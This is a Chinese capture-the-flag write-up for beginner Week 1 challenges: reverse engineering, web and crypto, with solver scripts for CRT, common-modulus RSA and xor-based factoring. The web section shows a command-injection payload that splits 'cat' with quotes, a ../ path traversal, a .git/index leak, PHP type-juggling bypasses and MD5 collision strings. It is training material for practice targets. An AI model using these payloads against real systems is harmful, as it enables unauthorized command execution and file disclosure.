先和key的内容相加，再和key的内容异或，最后相减，有够复杂的

我们直接逆向也是这个思路

![](./images/119.webp)

key是这个wwqessgxsddkaao123wms

然后密文是上边这个

![](./images/120.png)

最后要和这个比

```
解密第三步：
    for i in range(data_length):
        decrypted[i] = (decrypted[i] + ord(key[i % key_length])) % 256

解密第二步：
    for i in range(data_length):
        decrypted[i] ^= ord(key[i % key_length])

解密第一步：
    for i in range(data_length):
        decrypted[i] = (decrypted[i] - ord(key[i % key_length])) % 256
```

然后就可以得到flag

flag{Add_X0r_and_Sub}

# Web

## [Week1] 前端小游戏

![](./images/121.webp)

![](./images/122.webp)

是一个小游戏

结果就算60秒点了30个也不给flag，浪费我时间。。

![](./images/123.webp)

在源代码可以看到game.js

然后我们点进去看看

![](./images/124.webp)

分高于30就发这些，这一眼base64

![](./images/125.webp)

flag{b7b3095a-97fa-4bec-a7a4-502746ceb949}

## [Week1] Ping??

![](./images/126.webp)

![](./images/127.webp)

好眼熟的题目，nss好像有一道差不多的

![](./images/128.webp)

差不多是在后边加&然后加命令

那我们也试试看

![](./images/129.webp)

但是不知道过滤了什么，我们试试看

OK没过滤&，可以这样子做

我们尝试127.0.0.1&c’at’ f*

直接就得到了

![](./images/130.webp)

flag{8ca4c143-4499-4f8f-9f18-c998a41431f6}

## [Week1] from_http

![](./images/131.webp)

好像所有新生赛都有的玩意

![](./images/132.webp)

OK啊，直接改user-agent

![](./images/133.webp)

照做就好?welcome=to

![](./images/134.webp)

the=?CTF

![](./images/135.webp)

![](./images/136.webp)

![](./images/137.webp)

比0xGame的好玩

![](./images/138.webp)

![](./images/139.webp)

![](./images/140.webp)

![](./images/141.webp)

![](./images/142.webp)

一步步跟着做就好啦，直接得到flag

flag{843d5687-0cfc-47b0-b481-30fcadaed18d}

## [Week1] Gitttttttt

![](./images/143.webp)

说是在有.git文件

其实也就是git泄露的题目，我们加上/.git/index看看，.git/index 文件是暂存区，记录了哪些文件被添加到了暂存区以及它们的状态。如果该文件被泄露，攻击者可以通过分析索引文件来了解哪些文件可能包含敏感信息，以及它们的版本状态。

![](./images/144.png)

发现有个txt，我们复制粘贴/flag_yooooooouuuuuu_caannnnnnnntttttttt_fiiiiiinnnndddme.txt

![](./images/145.webp)

flag{oH_I_NEzv0R_lEV3O_7lE_G&IT_ABgAZN}

## [Week1] 包含不明东西的食物？！

![](./images/146.webp)

投入锅里？看上去像文件上传漏洞，打开看看

![](./images/147.webp)

啊好像不是，不能上传

![](./images/148.webp)

只能写路径然后看文件

![](./images/149.webp)

这边源代码有提示

那一共我们在/var/www/html/backpack/路径，一般都会放在根目录，那我们要写四个../回退

![](./images/150.webp)

OK成功得到

flag{d78b163e-8722-4414-b239-960f65b387b5}

## [Week1] secret of php

![](./images/151.webp)

![](./images/152.webp)

很简单的php题，只是要严格不等于2025，但是intval($a, 0)之后为2025，那直接十六进制即可

a=0x7E9

![](./images/153.webp)

噢原来有好几题吗

![](./images/154.webp)

三部分

第一部分是经典md5，直接0e绕过，a=QNKCDZO&b=240610708，他们的md5都是0e开头，会被认为都是0

第二部分是值不一样，但是类型和md5值都一样，直接数组绕过aa[]=1&bb[]=2

第三部分要求更高了`(string)$a !== (string)$b`，但MD5哈希严格相等，我们使用URL编码后的字符串

![](./images/155.webp)

这边上下都可以

```
aaa = %4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%00%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%55%5d%83%60%fb%5f%07%fe%a2&bbb = %4d%c9%68%ff%0e%e3%5c%20%95%72%d4%77%7b%72%15%87%d3%6f%a7%b2%1b%dc%56%b7%4a%3d%c0%78%3e%7b%95%18%af%bf%a2%02%a8%28%4b%f3%6e%8e%4b%55%b3%5f%42%75%93%d8%49%67%6d%a0%d1%d5%5d%83%60%fb%5f%07%fe%a2
```

![](./images/156.webp)

可能是POST太长了传不过去，只需要把最后的改为GET传输即可

这边可以看到最后的flag

flag{56809c55-5956-45f4-9618-f2abac62ed68}

# Crypto

## [Week1] Basic Number theory

![](./images/157.webp)

![](./images/158.webp)

是一个基于中国剩余定理CRT的题目

![](./images/159.webp)

所以gift1可能是m mod p或者是-m mod p

所以我们最后可以解CRT式子

![](./images/160.webp)

只需要遍历四种情况，然后和m的值进行比较，选出其中最合适的转化为字节即可

```
from Crypto.Util.number import long_to_bytes

# 给定值
p = 71380997427449345634700552609577271052193856747526826598031269184817312570231
q = 65531748297495117965939047069388412545623909154912018722160805504300279801251
gift1 = 40365143212042701723922505647865230754866250738391105510918441288000789123995
gift2 = 10698628345523517254945893573969253712072344217500232111817321788145975103342

# 计算 n = p * q
n = p * q

# 定义CRT函数（针对两个模数）
def crt(a, p, b, q):
    """解方程组: x ≡ a mod p 且 x ≡ b mod q"""
    # 计算p在模q下的逆元
    inv_p = pow(p, -1, q)
    k = (b - a) * inv_p % q
    x = a + p * k
    return x % (p * q)

# 枚举四种情况
candidates = []
# 情况1: m ≡ gift1 mod p, m ≡ gift2 mod q
candidates.append(crt(gift1, p, gift2, q))
# 情况2: m ≡ gift1 mod p, m ≡ (q - gift2) mod q
candidates.append(crt(gift1, p, q - gift2, q))
# 情况3: m ≡ (p - gift1) mod p, m ≡ gift2 mod q
candidates.append(crt(p - gift1, p, gift2, q))
# 情况4: m ≡ (p - gift1) mod p, m ≡ (q - gift2) mod q
candidates.append(crt(p - gift1, p, q - gift2, q))

# 检查每个候选m
for i, m_candidate in enumerate(candidates):
    try:
        flag_candidate = long_to_bytes(m_candidate)
        # 检查是否包含常见flag格式（如可读ASCII）
        if flag_candidate.startswith(b'flag{') or all(32 <= byte < 127 for byte in flag_candidate):
            print(f"情况 {i+1} 成功: {flag_candidate}")
            break
    except:
        continue
else:
    print("未找到有效flag，请检查枚举情况。")
```

情况 4 成功: b‘flag{Th3_c0rner5t0ne_0f_C2ypt0gr@phy}’

## [Week1] two Es

![](./images/161.webp)

这边依旧打开

![](./images/162.webp)

可以大概看见这些内容，是一道RSA的共模攻击

想象一下，您用同一把锁（模数 `n`）但不同的钥匙齿纹（加密指数 `e1`和 `e2`）给同一个箱子（明文 `m`）上锁，得到了两把不同的锁具（密文 `c1`和 `c2`）。共模攻击就像是一位锁匠，他不需要知道锁的内部结构（私钥 `d`或 `p`, `q`），仅仅通过观察这两把锁具和钥匙齿纹，就能巧妙地打开箱子。

![](./images/163.webp)

由于我们知道了n，e1，e2，c1，c2

所以可以通过扩展欧几里得算法找到整数s1和s2使得e1*s1+e2*s2=1

所以现在我们有了s1和s2

由于我们知道

c1 ≡ m^e1 (mod n)

c2 ≡ m^e2 (mod n)

如果我们对密文进行如下运算：

c1^s1 · c2^s2 mod n

接下来，我们一步步推导：

c1^s1 · c2^s2 mod n

≡ (m^e1)^s1 · (m^e2)^s2 mod n（将 c1, c2用其定义替换）

≡ m^(e1·s1) · m^(e2·s2) mod n（幂的乘方法则：(a^b)^c = a^(b·c)）

≡ m^(e1·s1 + e2·s2) mod n（同底数幂相乘，指数相加）

请注意，指数部分 e1·s1 + e2·s2正是我们根据贝祖定理得到的 1！

所以，上式最终简化为：

≡ m^1 mod n

≡ m

所以我们这样子就能通过共模攻击得到m了

```
from Crypto.Util.number import long_to_bytes
import math

# 给定数据
n = 118951231851047571559217335117170383889369241506334435506974203511684612137655707364175506626353185266191175920454931743776877868558249224244622243762576178613428854425451444084313631798543697941971483572795632393388563520060136915983419489153783614798844426447471675798105689571205618922034550157013396634443
e1 = 2819786085
e2 = 4203935931
c1 = 104852820628577684483432698430994392212341947538062367608937715761740532036933756841425619664673877530891898779701009843985308556306656168566466318961463247186202599188026358282735716902987474154862267239716349298652942506512193240265260314062483869461033708176350145497191865168924825426478400584516421567974
c2 = 43118977673121220602933248973628727040318421596869003196014836853751584691920445952955467668612608693138227541764934104815818143729167823177291260165694321278079072309885687887255739841571920269405948846600660240154954071184064262133096801059918060973055211029726526524241753473771587909852399763354060832968

# 计算 e1 和 e2 的 GCD
d = math.gcd(e1, e2)
print(f"GCD of e1 and e2: {d}")

# 扩展欧几里得算法，找到 s1 和 s2 使得 e1*s1 + e2*s2 = d
def extended_gcd(a, b):
    if b == 0:
        return (1, 0, a)
    else:
        x, y, g = extended_gcd(b, a % b)
        return (y, x - (a // b) * y, g)

s1, s2, _ = extended_gcd(e1, e2)
print(f"s1 = {s1}, s2 = {s2}")

# 处理负指数：如果 s1 或 s2 为负，计算对应密文的模逆元
if s1 < 0:
    c1_inv = pow(c1, -1, n)
    c1_val = pow(c1_inv, -s1, n)
else:
    c1_val = pow(c1, s1, n)

if s2 < 0:
    c2_inv = pow(c2, -1, n)
    c2_val = pow(c2_inv, -s2, n)
else:
    c2_val = pow(c2, s2, n)

# 计算 T = c1^s1 * c2^s2 mod n = m^d mod n
T = (c1_val * c2_val) % n

# 尝试计算 T 的立方根（因为 d=3）
def integer_cube_root(x):
    # 使用二分查找计算整数立方根
    if x < 0:
        return -integer_cube_root(-x)
    low, high = 0, x
    while low <= high:
        mid = (low + high) // 2
        mid3 = mid ** 3
        if mid3 < x:
            low = mid + 1
        elif mid3 > x:
            high = mid - 1
        else:
            return mid  # 找到精确立方根
    return None  # 不是精确立方根

m_candidate = integer_cube_root(T)
if m_candidate is not None:
    # 验证解密结果是否为文本
    flag = long_to_bytes(m_candidate)
    try:
        print(flag.decode())
    except UnicodeDecodeError:
        print("Found integer but not valid text. Trying alternative methods...")
        # 如果直接立方根失败，可能 m^3 >= n，需要解模方程 x^3 ≡ T mod n
        # 但由于 n 是合数且大，分解困难，这里尝试小根攻击或其它方法可能不适用
        # 建议检查 m 是否较小，或使用更高级的工具（如 gmpy2）
else:
    print("T is not a perfect cube.可能需要更复杂的攻击（如分解 n 或使用 Coppersmith 方法）。")
```

GCD of e1 and e2: 3

s1 = -301370735, s2 = 202144138

flag{s01v3_rO0T_bY_7he_S4mE_m0dU1u5}

## [Week1] xorRSA

![](./images/164.webp)

叫xorRSA，看来是异或和RSA合起来了

![](./images/165.webp)

告诉了我们p*q和p^q的值

这边其实就是解方程组

![](./images/166.webp)

由于真的很大，似乎没有那么简单，z3一直都解不出来

![](./images/167.webp)

麻烦的很啊。。以后还是让谢晨做密码算了

```
from Cryptodome.Util.number import long_to_bytes, inverse

n = int("18061840786617912438996345214060567122008006566608565470922708255493870675991346333993136865435336505071047681829600696007854811200192979026938621307808394735367086257150823868393502421947362103403305323343329530015886676141404847528567199164203106041887980250901224907217271412495658238000428155863230216487699143138174899315041844320680520430921010039515451825289303532974354096690654604842256150621697967106463329359391655215554171614421198047559849727235032270127681416682155240317343037276968357231651722266548626117109961613350614054537118394055824940789414473424585411579459583308685751324937629321503890169493")
e = 65537
c = int("17953801553187442264071031639061239403375267544951822039441227630063465978993165328404783737755442118967031318698748459837999730471765908918892704038188635488634468552787554559846820727286284092716064629914340869208385181357615817945878013584555521801850998319665267313161882027213027139165137714815505996438717880253578538572193138954426764798279057176765746717949395519605845713927900919261836299232964938356193758253134547047068462259994112344727081440167173365263585740454211244943993795874099027593823941471126840495765154866313478322190748184566075583279428244873773602323938633975628368752872219283896862671494")
x = int("88775678961253172728085584203578801290397779093162231659217341400681830680568426254559677076410830059833478580229352545860384843730990300398061904514493264881401520881423698800064247530838838305224202665605992991627155227589402516343855527142200730379513934493657380099647739065365753038212480664586174926100")

def recover_prime_from_xor(n, x):
    bits = n.bit_length()
    candidates = [0]  # possible low bits of p
    for i in range(bits):
        mask = (1 << (i+1)) - 1
        a_low = x & mask
        n_low = n & mask
        new = []
        for p_low in candidates:
            for b in (0, 1):
                p_try = p_low | (b << i)
                q_try = p_try ^ a_low
                if (p_try * q_try) & mask == n_low:
                    new.append(p_try)
        if not new:
            raise ValueError(f"no fit at bit {i}")
        candidates = new  # 保持所有可能，通常数量很小
    # 尝试哪些候选是真正的质因子
    for p in candidates:
        if p and n % p == 0:
            return p
        q = p ^ x
        if q and n % q == 0:
            return n // q
    raise ValueError("no factor found")

p = recover_prime_from_xor(n, x)
q = n // p
phi = (p-1)*(q-1)
d = inverse(e, phi)
m = pow(c, d, n)
flag = long_to_bytes(m)
print("p bitlen =", p.bit_length(), "q bitlen =", q.bit_length())
print("flag =", flag)
```

flag{U5e_PruN1ng_41g0rI7hm_tO_sEarch}

## [Week1] beyondHex

![](./images/168.webp)

![](./images/169.png)

就那么点条件，说是Hex结果有个G

怀疑一下十七进制

![](./images/170.webp)

一眼出了，这就是flag

![](./images/171.webp)

所以这题只是个简单的十七进制转化而已

flag{welc0me_t0_?CTF!}

## [Week1] Strange Machine

![](./images/172.webp)

![](./images/173.webp)

打开来需要先改为utf-8编码

然后大概就长成这样子

![](./images/174.webp)

攻击步骤大约如上，我们试着填填看

![](./images/175.webp)

确实输入一样的都不一样了，我们尝试计算出左移的偏移量

正好是左移12位

所以是offset=12
